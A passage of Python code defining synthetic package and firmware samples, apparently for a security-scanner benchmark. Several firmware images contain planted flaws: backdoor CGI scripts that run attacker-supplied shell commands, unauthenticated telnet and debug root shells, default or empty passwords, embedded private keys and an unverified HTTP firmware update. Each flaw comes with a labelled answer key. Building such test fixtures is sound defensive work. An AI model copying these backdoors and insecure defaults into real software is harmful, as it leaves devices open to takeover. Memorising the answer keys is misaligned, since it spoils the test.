        "-c:v", "libx264", "-crf", str(crf), "-preset", preset,
        dst,
    ]
    subprocess.run(cmd, check=True)
    return dst


def transcode_shell(cmd_string):
    # Documented as taking a *trusted, locally authored* ffmpeg command
    # line (e.g. from the user's own config file), not external input.
    subprocess.run(shlex.split(cmd_string), check=True)
""",
        "video_transcode_cli-1.0.dist-info/METADATA": """Metadata-Version: 2.1
Name: video-transcode-cli
Version: 1.0.0
Summary: Thin CLI around ffmpeg for batch transcoding
""",
    },
    problem="",
))

HARMLESS.append(PackageSample(
    name="modelweights-fetcher",
    kind="wheel",
    files={
        "modelweights_fetcher/__init__.py": """\
import hashlib
import os
import urllib.request

_CDN = "https://models.example.invalid"
_KNOWN_HASHES = {
    "tiny-embedder-v1.bin": "3b1e1e9c7a1f6b1f0b7e1c9a2d4e5f60718293a4b5c6d7e8f90a1b2c3d4e5f6",
}


def fetch(name, dest_dir="~/.cache/modelweights"):
    dest_dir = os.path.expanduser(dest_dir)
    os.makedirs(dest_dir, exist_ok=True)
    dest = os.path.join(dest_dir, name)
    urllib.request.urlretrieve(f"{_CDN}/{name}", dest)
    digest = hashlib.sha256(open(dest, "rb").read()).hexdigest()
    expected = _KNOWN_HASHES.get(name)
    if expected and digest != expected:
        os.remove(dest)
        raise ValueError(f"checksum mismatch for {name}")
    return dest
""",
        "modelweights_fetcher-1.0.dist-info/METADATA": """Metadata-Version: 2.1
Name: modelweights-fetcher
Version: 1.0.0
Summary: Download and checksum-verify published model weight files
""",
    },
    problem="",
))

HARMLESS.append(PackageSample(
    name="dotenv-strict",
    kind="wheel",
    files={
        "dotenv_strict/__init__.py": """\
import os


def load(path=".env", required=()):
    values = {}
    if os.path.exists(path):
        with open(path) as f:
            for line in f:
                line = line.strip()
                if not line or line.startswith("#") or "=" not in line:
                    continue
                k, _, v = line.partition("=")
                values[k.strip()] = v.strip().strip('"')
    missing = [k for k in required if k not in values and k not in os.environ]
    if missing:
        raise RuntimeError(f"Missing required settings: {missing}")
    return values
""",
        "dotenv_strict-1.0.dist-info/METADATA": """Metadata-Version: 2.1
Name: dotenv-strict
Version: 1.0.0
Summary: Load a local .env file with required-key validation
""",
    },
    problem="",
))

# ==========================================================================
# FIRMWARE (10 root filesystems: 7 with problems ~30 total, 3 clean)
# ==========================================================================

_ETC_GROUP = "root:x:0:\nwheel:x:10:root\nnobody:x:65534:\n"

FIRMWARE.append(FirmwareSample(
    name="hr-wr841-router",
    files={
        "etc/passwd": (
            "root:x:0:0:root:/root:/bin/sh\n"
            "admin:x:0:0:admin:/root:/bin/sh\n"
            "support:x:0:0:support:/root:/bin/sh\n"
            "nobody:x:65534:65534:nobody:/:/bin/false\n"
        ),
        "etc/group": _ETC_GROUP,
        "etc/shadow": (
            "root:$1$ab12cd34$3Zkax9jI.sr4M/zV5UR6o1:17000:0:99999:7:::\n"
            "admin:$1$ab12cd34$3Zkax9jI.sr4M/zV5UR6o1:17000:0:99999:7:::\n"
            "support:$1$dbg4455$1KX6yoXNdRnd.L04w1JXY.:17000:0:99999:7:::\n"
            "nobody:*:17000:0:99999:7:::\n"
        ),
        "etc/inetd.conf": (
            "telnet stream tcp nowait root /usr/sbin/telnetd telnetd -i\n"
            "ftp stream tcp nowait root /usr/sbin/ftpd ftpd -w\n"
        ),
        "etc/init.d/S50telnet": (
            "#!/bin/sh\n"
            "# starts an unauthenticated telnet shell on all interfaces\n"
            "/usr/sbin/telnetd -l /bin/sh &\n"
        ),
        "etc/dnsmasq.conf": (
            "interface=br-lan\n"
            "dhcp-range=192.168.1.100,192.168.1.249,12h\n"
            "# bundled dnsmasq 2.76 - predates the 2017 'DNSmasquerade' CVE fixes\n"
        ),
        "etc/config/wireless": (
            "config wifi-iface\n"
            "\toption device 'radio0'\n"
            "\toption mode 'ap'\n"
            "\toption ssid 'HomeRouter-5G'\n"
            "\toption encryption 'psk2'\n"
            "\toption key '12345678'\n"
        ),
        "usr/sbin/dnsmasq": _elf(["dnsmasq-2.76", "Copyright (c) 2000-2016 Simon Kelley"]),
        "usr/sbin/telnetd": _elf(["BusyBox v1.19.4 (2014-03-28 11:05:58 CST) multi-call binary."]),
        "bin/busybox": _elf(["BusyBox v1.19.4 (2014-03-28 11:05:58 CST) multi-call binary."]),
    },
    links={"bin/sh": "busybox"},
    problems=[
        ("etc/shadow", "root account password hash is 'admin' (weak, default credential)."),
        ("etc/passwd", "hidden 'support' account shares root's uid 0 and is not documented anywhere in the config."),
        ("etc/inetd.conf", "telnetd and an anonymous-write ftpd are both started unauthenticated on all interfaces."),
        ("etc/dnsmasq.conf", "bundled dnsmasq 2.76 predates fixes for the 2017 'DNSmasquerade' remote-code-execution CVEs (CVE-2017-14491 etc.)."),
        ("etc/config/wireless", "default/weak WPA2 pre-shared key '12345678' shipped in the stock config."),
    ],
))

FIRMWARE.append(FirmwareSample(
    name="xm-ip-camera",
    files={
        "etc/passwd": "root:x:0:0:root:/:/bin/sh\nnobody:x:65534:65534:nobody:/:/bin/false\n",
        "etc/group": _ETC_GROUP,
        "etc/shadow": "root::17000:0:99999:7:::\nnobody:*:17000:0:99999:7:::\n",
        "etc/inittab": (
            "::sysinit:/etc/init.d/rcS\n"
            "::respawn:/usr/sbin/telnetd -l /bin/sh\n"
        ),
        "etc/rtsp.conf": (
            "port=554\n"
            "auth_required=0\n"
            "# RTSP stream reachable with no credentials whatsoever\n"
        ),
        "etc/ssl/private/device.key": (
            "-----BEGIN RSA PRIVATE KEY-----\n"
            "MIIBOgIBAAJBAKj34GkxFhD90vcNLYLInFEX6Ppy1tPf9Cnzj4p4WGeKLs1Pt8Qu\n"
            "KUpRKfFLfRYC9AIKjbJTWit+CqvjWYzvQwECAwEAAQJAIJLixBy2qpFoS4DSmoEm\n"
            "o3qGy0t6z09AIJtzxpTTEMqumfunQv5sQRc5EdeXTaRDu9aPXUWpQpTWZDj2YA2gkQ==\n"
            "-----END RSA PRIVATE KEY-----\n"
        ),
        "usr/sbin/telnetd": _elf(["BusyBox v1.20.2 multi-call binary."]),
        "usr/lib/libssl.so.1.0.0": _elf(["OpenSSL 1.0.1f 6 Jan 2014"]),
        "bin/busybox": _elf(["BusyBox v1.20.2 multi-call binary."]),
    },
    links={"bin/sh": "busybox"},
    problems=[
        ("etc/shadow", "root account has an empty password hash field - logging in as root needs no password at all."),
        ("etc/inittab", "telnetd is respawned forever directly from init, exposing an unauthenticated root shell on the network."),
        ("etc/rtsp.conf", "the camera's RTSP video stream explicitly disables authentication (auth_required=0)."),
        ("usr/lib/libssl.so.1.0.0", "bundles OpenSSL 1.0.1f, the version vulnerable to Heartbleed (CVE-2014-0160)."),
        ("etc/ssl/private/device.key", "a private TLS key is baked into the firmware image and shared by every unit of this model."),
    ],
))

FIRMWARE.append(FirmwareSample(
    name="nvr-dvr-8ch",
    files={
        "etc/passwd": "root:x:0:0:root:/:/bin/sh\nnobody:x:65534:65534:nobody:/:/bin/false\n",
        "etc/group": _ETC_GROUP,
        "etc/shadow": "root:$6$camRootSalt1$/g6eR.vR.QB9MtO6h8CRjs/fCenohnUDyOWoddW7n5fIh9B/fyadmi3pfBL9NWvyCaiLW8ffZBug8ndYbtlZl.:18000:0:99999:7:::\nnobody:*:18000:0:99999:7:::\n",
        "etc/dropbear/dropbear_rsa_host_key": (
            "-----BEGIN RSA PRIVATE KEY-----\n"
            "MIIBOwIBAAJBAL8z6qzS1Z2GvF1xN0t5Pq2hR6Lw3f0XU4K1+Df9S0zZ0xWJqD1k\n"
            "p9+0q1DkVZ3wTqe1EwYvYzk0zD2v5m0CAwEAAQJAV7aC2m5h9xWy0v2u1Xy3dY5B\n"
            "-----END RSA PRIVATE KEY-----\n"
        ),
        "etc/lighttpd.conf": (
            "server.port = 80\n"
            "server.document-root = \"/www\"\n"
            "# default web UI login, left at factory settings\n"
            "auth.backend.plain.userfile = \"/etc/lighttpd.user\"\n"
        ),
        "etc/lighttpd.user": "admin:admin\n",
        "etc/init.d/S60upnp": (
            "#!/bin/sh\n"
            "# opens an automatic port-forward from the WAN to the web UI\n"
            "/usr/sbin/miniupnpd -f /etc/upnp.conf &\n"
        ),
        "www/cgi-bin/debug.cgi": (
            "#!/bin/sh\n"
            "# undocumented debug endpoint; runs the 'cmd' query parameter\n"
            "# with no authentication check at all\n"
            "echo \"Content-type: text/plain\"\n"
            "echo\n"
            "eval $QUERY_STRING_CMD\n"
        ),
        "usr/sbin/dropbear": _elf(["Dropbear sshd v2016.74"]),
        "bin/busybox": _elf(["BusyBox v1.22.1 multi-call binary."]),
    },
    links={"bin/sh": "busybox"},
    problems=[
        ("etc/lighttpd.user", "web admin UI ships with the default credential admin/admin in cleartext."),
        ("usr/sbin/dropbear", "bundles Dropbear 2016.74, predating fixes for several publicly disclosed Dropbear authentication/memory-safety CVEs."),
        ("etc/init.d/S60upnp", "UPnP automatically opens a WAN-facing port forward to the admin web UI on every boot."),
        ("www/cgi-bin/debug.cgi", "an unauthenticated CGI script evaluates an attacker-supplied 'cmd' parameter as a shell command - a remote command-injection backdoor."),
        ("etc/dropbear/dropbear_rsa_host_key", "the SSH host private key is baked into the firmware image, identical across every unit of this model."),
    ],
))

FIRMWARE.append(FirmwareSample(
    name="cm-cable-modem",
    files={
        "etc/passwd": "root:x:0:0:root:/:/bin/sh\nnobody:x:65534:65534:nobody:/:/bin/false\n",
        "etc/group": _ETC_GROUP,
        "etc/shadow": "root:!:17500:0:99999:7:::\nnobody:*:17500:0:99999:7:::\n",
        "etc/inittab": (
            "::sysinit:/etc/init.d/rcS\n"
            "::respawn:/usr/sbin/debugshell -p 9999\n"
        ),
        "etc/tr069.conf": (
            "acs_url=http://203.0.113.5/acs\n"
            "acs_username=cwmp\n"
            "acs_password=cwmp123\n"
            "# TR-069 management credentials stored in plaintext\n"
        ),
        "usr/sbin/debugshell": _elf(["BusyBox v1.21.0 multi-call binary.", "debug shell - no auth"]),
        "bin/busybox": _elf(["BusyBox v1.21.0 multi-call binary."]),
    },
    links={"bin/sh": "busybox"},
    problems=[
        ("etc/inittab", "a root-privileged debug shell listens on TCP port 9999 with no authentication, started directly by init and respawned forever."),
        ("etc/tr069.conf", "the ISP management (TR-069/CWMP) credentials used to remotely configure the modem are stored in plaintext."),
        ("etc/tr069.conf", "the TR-069 ACS endpoint is plain HTTP rather than HTTPS, so those credentials and commands travel unencrypted."),
        ("usr/sbin/debugshell", "bundles a BusyBox-era (v1.21.0) debug shell binary with multiple long-fixed public vulnerabilities in its applets."),
    ],
))

FIRMWARE.append(FirmwareSample(
    name="smrt-plug-v2",
    files={
        "etc/passwd": "root:x:0:0:root:/:/bin/sh\nnobody:x:65534:65534:nobody:/:/bin/false\n",
        "etc/group": _ETC_GROUP,
        "etc/shadow": "root:$6$plugroot1$M0ux.XdjzRic70ypVh3k30ZaPqivNnB52xgykTHLqUSzhsz4JQ4M0pTvP1lVTQBVO..QKsOjD46NE2IjReAqd0:17800:0:99999:7:::\nnobody:*:17800:0:99999:7:::\n",
        "etc/wifi.conf": (
            "ssid=HomeWiFi\n"
            "psk=changeme123\n"
            "cloud_api_key=sk_live_0000000000000000000000\n"
            "# cloud API key for the vendor's mobile app backend, stored in the clear\n"
        ),
        "etc/mosquitto.conf": (
            "listener 1883 0.0.0.0\n"
            "allow_anonymous true\n"
            "# local MQTT broker reachable from the whole LAN with no credentials\n"
        ),
        "etc/update.sh": (
            "#!/bin/sh\n"
            "# fetches the next firmware image over plain HTTP with no signature\n"
            "# or checksum verification before flashing it\n"
            "wget -O /tmp/fw.bin http://198.51.100.12/firmware/latest.bin\n"
            "flash_write /tmp/fw.bin\n"
        ),
        "bin/busybox": _elf(["BusyBox v1.30.1 multi-call binary."]),
    },
    links={"bin/sh": "busybox"},
    problems=[
        ("etc/shadow", "root password is the weak default '12345'."),
        ("etc/wifi.conf", "the vendor cloud API key is stored in plaintext alongside the WiFi password."),
        ("etc/mosquitto.conf", "the local MQTT broker allows anonymous connections from any device on the LAN (and, if port-forwarded, the internet)."),
        ("etc/update.sh", "firmware updates are fetched over unauthenticated plain HTTP and flashed with no signature or checksum verification, allowing a man-in-the-middle to push arbitrary firmware."),
    ],
))

FIRMWARE.append(FirmwareSample(
    name="budget-router-mk2",
    files={
        "etc/passwd": (
            "root:x:0:0:root:/root:/bin/sh\n"
            "admin:x:0:0:admin:/root:/bin/sh\n"
            "user:x:1000:1000:user:/home/user:/bin/sh\n"
            "nobody:x:65534:65534:nobody:/:/bin/false\n"
        ),
        "etc/group": _ETC_GROUP,
        "etc/shadow": (
            "root:$1$brXc3511$83dPnz8KnM6PAFV8Nscxd/:16500:0:99999:7:::\n"
            "admin:$1$brAdmin1$zxpMIcPx.j4.7h/RS3fat1:16500:0:99999:7:::\n"
            "user:$1$rt5900ab$xyq.m2d7H.t4jD4ZXmbF5.:16500:0:99999:7:::\n"
            "nobody:*:16500:0:99999:7:::\n"
        ),
        "etc/inittab": "::respawn:/usr/sbin/telnetd -l /bin/sh -p 23\n",
        "etc/init.d/S45dnsmasq": "#!/bin/sh\n/usr/sbin/dnsmasq -C /etc/dnsmasq.conf\n",
        "usr/sbin/dnsmasq": _elf(["dnsmasq-2.72"]),
        "usr/sbin/telnetd": _elf(["BusyBox v1.12.1 multi-call binary."]),
        "bin/busybox": _elf(["BusyBox v1.12.1 multi-call binary."]),
    },
    links={"bin/sh": "busybox"},
    problems=[
        ("etc/shadow", "root account uses the password 'xc3511', one of the hardcoded default credentials from the public Mirai botnet credential list."),
        ("etc/shadow", "admin account uses the password 'admin', also on the Mirai default-credential list."),
        ("etc/shadow", "the unprivileged 'user' account has an empty password."),
        ("etc/inittab", "telnetd is started on boot with no authentication and respawned forever if killed."),
        ("usr/sbin/dnsmasq", "bundles dnsmasq 2.72, several major versions behind and missing a decade of security fixes."),
    ],
))

FIRMWARE.append(FirmwareSample(
    name="hybrid-nvr-cam",
    files={
        "etc/passwd": "root:x:0:0:root:/:/bin/sh\nnobody:x:65534:65534:nobody:/:/bin/false\n",
        "etc/group": _ETC_GROUP,
        "etc/shadow": "root:$1$wificam1$4L9UxGE7crY7he61lHX2o1:17200:0:99999:7:::\nnobody:*:17200:0:99999:7:::\n",
        "etc/snmpd.conf": (
            "rocommunity public\n"
            "rwcommunity private\n"
            "# SNMP left at the factory-default community strings, read-write\n"
        ),
        "usr/sbin/webs": _elf([
            "lighttpd/1.4.35",
            "DEBUGCMD:970214",  # undocumented magic string the cgi below checks for
        ]),
        "www/cgi-bin/sysinfo.cgi": (
            "#!/bin/sh\n"
            "# normal diagnostics page, except for one undocumented branch:\n"
            "if [ \"$HTTP_X_DEBUG_KEY\" = \"970214\" ]; then\n"
            "  /bin/sh -c \"$HTTP_X_DEBUG_CMD\"\n"
            "  exit 0\n"
            "fi\n"
            "echo \"Content-type: text/plain\"; echo; uptime\n"
        ),
        "bin/busybox": _elf(["BusyBox v1.23.2 multi-call binary."]),
    },
    links={"bin/sh": "busybox"},
    problems=[
        ("etc/shadow", "root account has an empty password."),
        ("etc/snmpd.conf", "SNMP is left at the default read-write community strings 'public'/'private', exposing full device control."),
        ("www/cgi-bin/sysinfo.cgi", "a hardcoded magic header value ('970214', matching a string embedded in the webs binary) unlocks an unauthenticated remote shell command backdoor in the otherwise-normal diagnostics CGI."),
    ],
))

FIRMWARE.append(FirmwareSample(
    name="modern-mesh-router",
    files={
        "etc/passwd": "root:x:0:0:root:/root:/bin/sh\nnobody:x:65534:65534:nobody:/:/bin/false\n",
        "etc/group": _ETC_GROUP,
        "etc/shadow": "root:*:19700:0:99999:7:::\nnobody:*:19700:0:99999:7:::\n",
        "etc/dropbear/dropbear_rsa_host_key": (
            "-----BEGIN OPENSSH PRIVATE KEY-----\n"
            "b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAAAMwAAAAtzc2gtZWQy\n"
            "NTUxOQAAACBleGFtcGxlZmFrZWtleWJvZHlvbmx5Zm9ydGVzdGluZ3B1cnBvc2U=\n"
            "-----END OPENSSH PRIVATE KEY-----\n"
        ),
        "etc/config/firewall": (
            "config defaults\n"
            "\toption input 'REJECT'\n"
            "\toption output 'ACCEPT'\n"
            "\toption forward 'REJECT'\n"
            "config zone\n"
            "\toption name 'wan'\n"
            "\toption input 'REJECT'\n"
            "\toption masq '1'\n"
        ),
        "etc/config/wireless": (
            "config wifi-iface\n"
            "\toption ssid 'MeshHome'\n"
            "\toption encryption 'sae'\n"
            "\toption key 'Tr0ub4dor&correct-horse-battery'\n"
        ),
        "usr/sbin/dropbear": _elf(["Dropbear sshd v2022.83"]),
        "usr/sbin/dnsmasq": _elf(["dnsmasq-2.90"]),
        "bin/busybox": _elf(["BusyBox v1.36.1 (2024-01-15 09:12:03 UTC) multi-call binary."]),
    },
    links={"bin/sh": "busybox"},
    problems=[],
))

FIRMWARE.append(FirmwareSample(
    name="locked-ip-camera",
    files={
        "etc/passwd": "root:x:0:0:root:/:/bin/sh\nnobody:x:65534:65534:nobody:/:/bin/false\n",
        "etc/group": _ETC_GROUP,
        "etc/shadow": "root:*:19700:0:99999:7:::\nnobody:*:19700:0:99999:7:::\n",
        "etc/rtsp.conf": "port=554\nauth_required=1\ntls_only=1\n",
        "etc/lighttpd.conf": (
            "server.port = 443\n"
            "ssl.engine = \"enable\"\n"
            "ssl.pemfile = \"/etc/ssl/device.pem\"\n"
            "server.modules += (\"mod_auth\")\n"
        ),
        "usr/lib/libssl.so.3": _elf(["OpenSSL 3.0.13 30 Jan 2024"]),
        "usr/sbin/lighttpd": _elf(["lighttpd/1.4.76"]),
        "bin/busybox": _elf(["BusyBox v1.35.0 multi-call binary."]),
    },
    links={"bin/sh": "busybox"},
    problems=[],
))

FIRMWARE.append(FirmwareSample(
    name="enterprise-ap-clean",
    files={
        "etc/passwd": "root:x:0:0:root:/root:/bin/sh\nnobody:x:65534:65534:nobody:/:/bin/false\n",
        "etc/group": _ETC_GROUP,
        "etc/shadow": "root:*:19800:0:99999:7:::\nnobody:*:19800:0:99999:7:::\n",
        "etc/ssh/sshd_config": (
            "PermitRootLogin no\n"
            "PasswordAuthentication no\n"
            "PubkeyAuthentication yes\n"
            "ListenAddress 192.168.1.1\n"
        ),
        "etc/config/firewall": (
            "config zone\n"
            "\toption name 'wan'\n"
            "\toption input 'REJECT'\n"
            "\toption forward 'REJECT'\n"
            "config rule\n"
            "\toption name 'Deny-Telnet'\n"
            "\toption dest_port '23'\n"
            "\toption target 'REJECT'\n"
        ),
        "usr/sbin/dropbear": _elf(["Dropbear sshd v2022.83"]),
        "bin/busybox": _elf(["BusyBox v1.36.1 (2024-01-15 09:12:03 UTC) multi-call binary."]),
    },
    links={"bin/sh": "busybox"},
    problems=[],
))
